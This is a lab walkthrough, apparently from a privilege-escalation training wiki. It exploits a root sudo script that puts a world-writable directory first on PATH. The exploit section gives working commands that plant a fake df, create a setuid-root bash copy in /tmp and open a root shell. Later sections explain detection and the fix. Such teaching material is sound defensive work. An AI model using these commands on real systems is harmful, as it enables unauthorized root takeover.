# C04 · Station C — Sudo wrapper · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Next:** [[C04-Station-D-Service-PATH]]
> **Host:** `hollow-ops-01` (`target-path`) · **Target:** `/opt/admin/disk-check.sh` (sudo NOPASSWD, root-owned)
> **The bug:** the sudo-run script exports its own `PATH` with a `0777` dir first, then calls `df` by bare name.

sudo's `secure_path` scrubs the `PATH` you hand it — and it does not matter, because the allowed script builds a dangerous `PATH` of its own.

---

## 1. Exploit — do this first

```bash
labuser1@target-path:~$ cat > /opt/admin/bin/df << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
labuser1@target-path:~$ chmod +x /opt/admin/bin/df
labuser1@target-path:~$ sudo /opt/admin/disk-check.sh
labuser1@target-path:~$ /tmp/rb -p
rb-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rb-5.2# cat /root/flag.txt
R2R{p4th_is_searched_left_to_right}
```

| Token | What it does |
|---|---|
| `/opt/admin/bin/df` | your fake `df` in the `0777` dir the script puts first on `PATH` |
| `cp /bin/bash /tmp/rb; chmod 6777` | stash a setuid-root bash; the sudo run is one-shot |
| `sudo /opt/admin/disk-check.sh` | the exact command the sudoers rule allows NOPASSWD |
| `/tmp/rb -p` | run the setuid copy; `-p` keeps EUID 0 |

---

## 2. How you find it

```bash
labuser1@target-path:~$ sudo -l
Matching Defaults entries for labuser1 on target-path:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin,
    use_pty

User labuser1 may run the following commands on target-path:
    (ALL) NOPASSWD: /opt/admin/disk-check.sh
labuser1@target-path:~$ ls -l /opt/admin/disk-check.sh
-rwxr-xr-x 1 root root ... /opt/admin/disk-check.sh
labuser1@target-path:~$ cat /opt/admin/disk-check.sh
...
export PATH="/opt/admin/bin:/usr/bin:/bin"
df -h /
labuser1@target-path:~$ ls -ld /opt/admin/bin
drwxrwxrwx 2 root root ... /opt/admin/bin
```

The script is mode `0755`, root-owned — you cannot edit it. You do not need to: it exports `PATH` with `/opt/admin/bin` (mode `0777`) first, then calls `df`.

## 3. Why it works

A bare command name sends the shell searching `$PATH` left to right; the first match runs. `secure_path` controls the environment sudo *starts* the script with, but the script then runs `export PATH="/opt/admin/bin:/usr/bin:/bin"` itself, so `df` resolves to your file. The script is already root, so your `df` runs as root.

## 4. Pitfalls

- Editing `disk-check.sh` fails — it is not writable. The plant goes in `/opt/admin/bin`.
- A `df` that is not executable is skipped; `chmod +x` is part of the exploit.
- Exporting `PATH` in *your* shell does nothing — `secure_path` drops it and the script overwrites `PATH` anyway. The lever is the script's own `PATH`, not yours.

## 5. Detect & fix

- **Detect:** grep sudo-run scripts for `PATH=` and bare command names, and `find /opt/admin/bin -type f`. A sudo script that assigns `PATH` to a `0777` directory is the finding. Recipes in [[Blue-Team-Playbook]].
- **Fix:** call `/usr/bin/df`, delete the `export PATH` line, and make `/opt/admin/bin` mode `0755` root-owned. Keep `secure_path`. More in [[Blue-Team-Playbook]].

## 6. What you learned

- `secure_path` protects the `PATH` sudo starts with — not one the allowed program sets afterwards.
- Home-grown admin wrappers that "prepend our helper dir" are the real-world version of this bug.
- Next, the same lookup driven by a service clock: [[C04-Station-D-Service-PATH]].

> Next: [[C04-Station-D-Service-PATH]] · Related: [[C04-Station-B-Cron-PATH]] · [[Blue-Team-Playbook]]
